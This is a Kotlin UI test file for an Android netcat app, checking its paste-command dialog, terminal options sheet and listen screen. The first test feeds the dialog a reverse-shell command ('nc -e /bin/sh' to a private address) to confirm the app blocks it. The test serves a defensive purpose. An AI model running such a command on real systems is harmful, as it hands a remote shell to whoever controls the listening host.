package org.mewx.nc.ui

import androidx.compose.ui.test.assertIsDisplayed
import androidx.compose.ui.test.hasSetTextAction
import androidx.compose.ui.test.junit4.createComposeRule
import androidx.compose.ui.test.onAllNodesWithText
import androidx.compose.ui.test.onFirst
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.performClick
import androidx.compose.ui.test.performScrollTo
import androidx.compose.ui.test.performTextReplacement
import androidx.test.core.app.ApplicationProvider
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.mewx.nc.NetcatApplication
import org.mewx.nc.data.prefs.AppSettingsState
import org.mewx.nc.data.prefs.AppThemeStyle
import org.mewx.nc.data.prefs.DarkModePreference
import org.mewx.nc.data.prefs.WorkspaceMode
import org.mewx.nc.engine.IpAddressFamily
import org.mewx.nc.engine.ParsedNetcatCommand
import org.mewx.nc.engine.TransportProtocol
import org.mewx.nc.ui.components.PasteNcCommandDialog
import org.mewx.nc.ui.listen.ListenScreen
import org.mewx.nc.ui.terminal.TerminalScreen
import org.mewx.nc.ui.theme.NetcatNgTheme
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35], qualifiers = "w412dp-h915dp-xxhdpi")
class NetcatProControlsComposeRobolectricTest {

    @get:Rule
    val composeRule = createComposeRule()

    @Test
    fun pasteNcCommandDialogValidatesBlocksUnsafeFlagsAndAppliesSafeCommand() {
        var applied: ParsedNetcatCommand? = null

        composeRule.setContent {
            NetcatNgTheme(darkModePreference = DarkModePreference.DARK, themeStyle = AppThemeStyle.DEEP_COBALT) {
                PasteNcCommandDialog(
                    onDismiss = {},
                    onApply = { parsed, _ -> applied = parsed }
                )
            }
        }

        // Entering unsafe `-e` command shows inline compliance error and does not apply
        composeRule.onNode(hasSetTextAction()).performTextReplacement("nc -e /bin/sh 192.168.1.50 9021")
        composeRule.onNodeWithText("Apply").performClick()
        composeRule.waitForIdle()
        assertEquals(null, applied)
        composeRule.onAllNodesWithText("blocked", substring = true).onFirst().assertIsDisplayed()
    }

    @Test
    fun pasteNcCommandDialogAppliesValidProCommand() {
        var applied: ParsedNetcatCommand? = null

        composeRule.setContent {
            NetcatNgTheme(darkModePreference = DarkModePreference.LIGHT, themeStyle = AppThemeStyle.DEEP_COBALT) {
                PasteNcCommandDialog(
                    initialCommand = "nc -6 -u -w 10 ::1 9055",
                    onDismiss = {},
                    onApply = { parsed, _ -> applied = parsed }
                )
            }
        }

        composeRule.onNodeWithText("Apply").performClick()
        composeRule.waitForIdle()
        assertTrue(applied != null)
        assertEquals("::1", applied!!.host)
        assertEquals(9055, applied!!.port)
        assertEquals(TransportProtocol.UDP, applied!!.protocol)
        assertEquals(IpAddressFamily.IPV6_ONLY, applied!!.ipFamily)
        assertEquals(10, applied!!.timeoutSec)
    }

    @Test
    fun terminalScreenProModeOpensOptionsSheetAndShowsTlsAndPasteControls() {
        val app = ApplicationProvider.getApplicationContext<NetcatApplication>()

        composeRule.setContent {
            NetcatNgTheme(darkModePreference = DarkModePreference.DARK, themeStyle = AppThemeStyle.DEEP_COBALT) {
                TerminalScreen(
                    container = app.container,
                    settings = AppSettingsState(onboardingCompleted = true, workspaceMode = WorkspaceMode.PRO),
                    onOpenSettings = {}
                )
            }
        }

        // Click live `$ nc ...` Pro CLI bar -> opens Netcat Options sheet
        composeRule.onAllNodesWithText("$ nc ", substring = true).onFirst().performClick()
        composeRule.waitForIdle()
        composeRule.onNodeWithText("Paste nc command…").assertIsDisplayed()
        composeRule.onNodeWithText("TLS / SSL (-c)").performScrollTo().assertIsDisplayed()
        composeRule.onNodeWithText("Close").performScrollTo().performClick()
    }

    @Test
    fun listenScreenExposesIpFamilyKeepOpenAndServerCliMirror() {
        val app = ApplicationProvider.getApplicationContext<NetcatApplication>()

        composeRule.setContent {
            NetcatNgTheme(darkModePreference = DarkModePreference.LIGHT, themeStyle = AppThemeStyle.DEEP_COBALT) {
                ListenScreen(
                    container = app.container,
                    onOpenSettings = {}
                )
            }
        }

        // Peer send command now includes `-N` for OpenBSD nc compatibility
        composeRule.onAllNodesWithText("-N", substring = true).onFirst().assertIsDisplayed()
        composeRule.onNodeWithText("IPv6 (-6)").performClick()
        composeRule.waitForIdle()

        // Switch to TCP/UDP Server mode -> verifies `-k` Keep Listening switch & `$ nc -6 -l -k` CLI preview
        composeRule.onNodeWithText("TCP/UDP Server").performClick()
        composeRule.waitForIdle()
        composeRule.onNodeWithText("Keep listening (-k)").performScrollTo().assertIsDisplayed()
        composeRule.onAllNodesWithText("$ nc -6 -l -k", substring = true).onFirst().assertIsDisplayed()
    }
}
